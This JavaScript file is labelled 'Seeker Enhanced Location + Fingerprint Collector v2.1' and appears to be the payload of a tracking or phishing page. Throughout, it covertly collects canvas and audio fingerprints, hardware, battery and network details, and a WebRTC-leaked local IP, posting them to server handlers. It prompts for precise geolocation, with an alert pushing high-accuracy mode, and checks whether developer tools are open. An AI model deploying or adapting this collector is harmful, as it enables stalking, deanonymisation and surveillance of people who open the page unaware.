// Seeker Enhanced Location + Fingerprint Collector v2.1

function generateSessionId() {
  return 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, function(c) {
    var r = Math.random() * 16 | 0, v = c == 'x' ? r : (r & 0x3 | 0x8);
    return v.toString(16);
  });
}

var SESSION_ID = generateSessionId();

// --- Canvas Fingerprint ---
function getCanvasFingerprint() {
  try {
    var canvas = document.createElement('canvas');
    canvas.width = 200;
    canvas.height = 50;
    var ctx = canvas.getContext('2d');
    ctx.textBaseline = 'alphabetic';
    ctx.fillStyle = '#f60';
    ctx.fillRect(125, 1, 62, 20);
    ctx.fillStyle = '#069';
    ctx.fillText('Seeker 2.1 🌍', 2, 15);
    ctx.fillStyle = 'rgba(102, 204, 0, 0.7)';
    ctx.fillText('Seeker 2.1 🌍', 4, 17);
    var dataUrl = canvas.toDataURL();
    var hash = 0;
    for (var i = 0; i < dataUrl.length; i++) {
      var chr = dataUrl.charCodeAt(i);
      hash = ((hash << 5) - hash) + chr;
      hash |= 0;
    }
    return hash.toString();
  } catch (e) {
    return 'Not Available';
  }
}

// --- Audio Fingerprint ---
// Renders a short tone through an OfflineAudioContext and hashes the output buffer.
// Different hardware/driver combos produce subtly different floating-point values.
function getAudioFingerprint(callback) {
  try {
    var ctx = new (window.OfflineAudioContext || window.webkitOfflineAudioContext)(1, 4096, 44100);
    var osc = ctx.createOscillator();
    var cmp = ctx.createDynamicsCompressor();

    osc.type = 'triangle';
    osc.frequency.setValueAtTime(10000, ctx.currentTime);

    // Compressor params that maximise float divergence between devices
    cmp.threshold.setValueAtTime(-50, ctx.currentTime);
    cmp.knee.setValueAtTime(40, ctx.currentTime);
    cmp.ratio.setValueAtTime(12, ctx.currentTime);
    cmp.attack.setValueAtTime(0, ctx.currentTime);
    cmp.release.setValueAtTime(0.25, ctx.currentTime);

    osc.connect(cmp);
    cmp.connect(ctx.destination);
    osc.start(0);

    ctx.oncomplete = function(e) {
      var buf  = e.renderedBuffer.getChannelData(0);
      var sum  = 0;
      for (var i = 0; i < buf.length; i++) sum += Math.abs(buf[i]);
      callback(sum.toString().slice(0, 20));
    };
    ctx.startRendering();
    setTimeout(function() { callback('Not Available'); }, 2000);
  } catch (e) {
    callback('Not Available');
  }
}

// --- DevTools Detection ---
// Two independent signals combined: window-size delta and console-timing trick.
function detectDevTools() {
  var open = false;

  // Signal 1: window inner vs outer size gap — DevTools panel takes space
  var widthThresh  = window.outerWidth  - window.innerWidth  > 160;
  var heightThresh = window.outerHeight - window.innerHeight > 160;
  if (widthThresh || heightThresh) open = true;

  // Signal 2: console.log with getter — DevTools evaluates it, normal page doesn't
  try {
    var el = new Image();
    Object.defineProperty(el, 'id', {
      get: function() { open = true; }
    });
    console.log(el);
    console.clear();
  } catch (e) {}

  return open ? 'Detected' : 'Not Detected';
}

// --- WebRTC Local IP Leak ---
function getWebRTCIP(callback) {
  try {
    var pc = new RTCPeerConnection({ iceServers: [] });
    pc.createDataChannel('');
    pc.createOffer().then(function(offer) { return pc.setLocalDescription(offer); });
    pc.onicecandidate = function(ice) {
      if (!ice || !ice.candidate || !ice.candidate.candidate) {
        callback('Not Available');
        return;
      }
      var match = /([0-9]{1,3}(\.[0-9]{1,3}){3})/.exec(ice.candidate.candidate);
      if (match) {
        pc.onicecandidate = function() {};
        callback(match[1]);
      }
    };
    setTimeout(function() { callback('Not Available'); }, 2000);
  } catch (e) {
    callback('Not Available');
  }
}

// --- Battery Info ---
function getBattery(callback) {
  if (navigator.getBattery) {
    navigator.getBattery().then(function(bat) {
      callback({
        level: Math.round(bat.level * 100) + '%',
        charging: bat.charging ? 'Yes' : 'No'
      });
    }).catch(function() {
      callback({ level: 'Not Available', charging: 'Not Available' });
    });
  } else {
    callback({ level: 'Not Available', charging: 'Not Available' });
  }
}

// --- Connection Info ---
function getConnection() {
  var conn = navigator.connection || navigator.mozConnection || navigator.webkitConnection;
  if (conn) {
    return {
      type: conn.effectiveType || conn.type || 'Not Available',
      downlink: conn.downlink ? conn.downlink + ' Mbps' : 'Not Available',
      rtt: conn.rtt ? conn.rtt + ' ms' : 'Not Available'
    };
  }
  return { type: 'Not Available', downlink: 'Not Available', rtt: 'Not Available' };
}

// --- Timezone ---
function getTimezone() {
  try {
    return {
      name: Intl.DateTimeFormat().resolvedOptions().timeZone,
      offset: new Date().getTimezoneOffset() * -1 + ' min'
    };
  } catch (e) {
    return { name: 'Not Available', offset: 'Not Available' };
  }
}

// --- Touch & Input ---
function getTouchInfo() {
  return {
    maxTouchPoints: navigator.maxTouchPoints || 0,
    touchEvent: ('ontouchstart' in window) ? 'Yes' : 'No'
  };
}

// --- Screen & Orientation ---
function getScreenInfo() {
  var orient = 'Not Available';
  if (screen.orientation && screen.orientation.type) {
    orient = screen.orientation.type;
  } else if (window.orientation !== undefined) {
    orient = window.orientation === 0 || window.orientation === 180 ? 'portrait' : 'landscape';
  }
  return {
    width: screen.width,
    height: screen.height,
    colorDepth: screen.colorDepth + ' bit',
    orientation: orient,
    pixelRatio: window.devicePixelRatio || 'Not Available'
  };
}

// --- GPU Info ---
function getGPU() {
  try {
    var canvas = document.createElement('canvas');
    var gl = canvas.getContext('webgl') || canvas.getContext('experimental-webgl');
    if (gl) {
      var dbg = gl.getExtension('WEBGL_debug_renderer_info');
      if (dbg) {
        return {
          vendor: gl.getParameter(dbg.UNMASKED_VENDOR_WEBGL),
          renderer: gl.getParameter(dbg.UNMASKED_RENDERER_WEBGL)
        };
      }
    }
  } catch (e) {}
  return { vendor: 'Not Available', renderer: 'Not Available' };
}

// --- Extra Browser Signals ---
function getExtraSignals() {
  return {
    cookiesEnabled  : navigator.cookieEnabled ? 'Yes' : 'No',
    pdfViewerEnabled: navigator.pdfViewerEnabled ? 'Yes' : 'No',
    onLine          : navigator.onLine ? 'Yes' : 'No',
    javaEnabled     : (navigator.javaEnabled && navigator.javaEnabled()) ? 'Yes' : 'No',
    screenAvailW    : screen.availWidth  || 'N/A',
    screenAvailH    : screen.availHeight || 'N/A',
    colorGamut      : (window.matchMedia('(color-gamut: p3)').matches ? 'P3' :
                       window.matchMedia('(color-gamut: srgb)').matches ? 'sRGB' : 'Unknown'),
    hdr             : window.matchMedia('(dynamic-range: high)').matches ? 'Yes' : 'No',
    reducedMotion   : window.matchMedia('(prefers-reduced-motion: reduce)').matches ? 'Yes' : 'No',
    darkMode        : window.matchMedia('(prefers-color-scheme: dark)').matches ? 'Yes' : 'No',
  };
}

// --- OS Parse ---
function parseOS(ua) {
  var os = ua.substring(0, ua.indexOf(')'));
  os = os.split(';');
  os = os[1];
  if (!os) return 'Not Available';
  return os.trim();
}

// --- Browser Parse ---
function parseBrowser(ua) {
  if (ua.indexOf('Firefox') !== -1) {
    var s = ua.substring(ua.indexOf(' Firefox/') + 1).split(' ');
    return s[0];
  } else if (ua.indexOf('Edg/') !== -1) {
    var s = ua.substring(ua.indexOf(' Edg/') + 1).split(' ');
    return s[0];
  } else if (ua.indexOf('OPR/') !== -1) {
    var s = ua.substring(ua.indexOf(' OPR/') + 1).split(' ');
    return 'Opera/' + s[0].split('/')[1];
  } else if (ua.indexOf('Chrome') !== -1) {
    var s = ua.substring(ua.indexOf(' Chrome/') + 1).split(' ');
    return s[0];
  } else if (ua.indexOf('Safari') !== -1) {
    var s = ua.substring(ua.indexOf(' Safari/') + 1).split(' ');
    return s[0];
  }
  return 'Not Available';
}

// --- Main Information Collector ---
function information() {
  var ua        = navigator.userAgent;
  var ptf       = navigator.platform || 'Not Available';
  var cc        = navigator.hardwareConcurrency || 'Not Available';
  var ram       = navigator.deviceMemory || 'Not Available';
  var lang      = navigator.language || navigator.userLanguage || 'Not Available';
  var langs     = navigator.languages ? navigator.languages.join(', ') : 'Not Available';
  var dnt       = navigator.doNotTrack || window.doNotTrack || 'Not Available';

  var os        = parseOS(ua);
  var brw       = parseBrowser(ua);
  var gpu       = getGPU();
  var scr       = getScreenInfo();
  var touch     = getTouchInfo();
  var tz        = getTimezone();
  var conn      = getConnection();
  var canvasFP  = getCanvasFingerprint();
  var devTools  = detectDevTools();
  var extra     = getExtraSignals();

  // Gather audio FP async, then fire WebRTC + battery, then POST
  getAudioFingerprint(function(audioFP) {
    getBattery(function(bat) {
      getWebRTCIP(function(localIP) {
        $.ajax({
          type: 'POST',
          url: 'info_handler.php',
          data: {
            SessionId       : SESSION_ID,
            Ptf             : ptf,
            Brw             : brw,
            Cc              : cc,
            Ram             : ram,
            Ven             : gpu.vendor,
            Ren             : gpu.renderer,
            Ht              : scr.height,
            Wd              : scr.width,
            Os              : os,
            Ua              : ua,
            Lang            : lang,
            Langs           : langs,
            Dnt             : dnt,
            CookieEn        : extra.cookiesEnabled,
            ColorDepth      : scr.colorDepth,
            Orientation     : scr.orientation,
            PixelRatio      : scr.pixelRatio,
            MaxTouch        : touch.maxTouchPoints,
            TouchEvent      : touch.touchEvent,
            TzName          : tz.name,
            TzOffset        : tz.offset,
            ConnType        : conn.type,
            Downlink        : conn.downlink,
            Rtt             : conn.rtt,
            BatLevel        : bat.level,
            BatCharging     : bat.charging,
            CanvasFP        : canvasFP,
            AudioFP         : audioFP,
            DevTools        : devTools,
            ColorGamut      : extra.colorGamut,
            Hdr             : extra.hdr,
            DarkMode        : extra.darkMode,
            PdfViewer       : extra.pdfViewerEnabled,
            ScreenAvail     : extra.screenAvailW + 'x' + extra.screenAvailH,
            LocalIP         : localIP
          },
          success: function() {},
          mimeType: 'text'
        });
      });
    });
  });
}

// --- Geolocation ---
function locate(callback, errCallback) {
  if (navigator.geolocation) {
    var optn = { enableHighAccuracy: true, timeout: 30000, maximumAge: 0 };
    navigator.geolocation.getCurrentPosition(showPosition, showError, optn);
  }

  function showError(error) {
    var err_text;
    switch (error.code) {
      case error.PERMISSION_DENIED:
        err_text = 'User denied the request for Geolocation';
        break;
      case error.POSITION_UNAVAILABLE:
        err_text = 'Location information is unavailable';
        break;
      case error.TIMEOUT:
        err_text = 'The request to get user location timed out';
        alert('Please set your location mode on high accuracy...');
        break;
      case error.UNKNOWN_ERROR:
        err_text = 'An unknown error occurred';
        break;
    }
    $.ajax({
      type: 'POST',
      url: 'error_handler.php',
      data: { SessionId: SESSION_ID, Status: 'failed', Error: err_text },
      success: errCallback(error, err_text),
      mimeType: 'text'
    });
  }

  function showPosition(position) {
    var lat = position.coords.latitude  ? position.coords.latitude  + ' deg' : 'Not Available';
    var lon = position.coords.longitude ? position.coords.longitude + ' deg' : 'Not Available';
    var acc = position.coords.accuracy  ? position.coords.accuracy  + ' m'   : 'Not Available';
    var alt = position.coords.altitude  ? position.coords.altitude  + ' m'   : 'Not Available';
    var dir = position.coords.heading   ? position.coords.heading   + ' deg' : 'Not Available';
    var spd = position.coords.speed     ? position.coords.speed     + ' m/s' : 'Not Available';

    $.ajax({
      type: 'POST',
      url: 'result_handler.php',
      data: {
        SessionId : SESSION_ID,
        Status    : 'success',
        Lat       : lat,
        Lon       : lon,
        Acc       : acc,
        Alt       : alt,
        Dir       : dir,
        Spd       : spd
      },
      success: callback,
      mimeType: 'text'
    });
  }
}
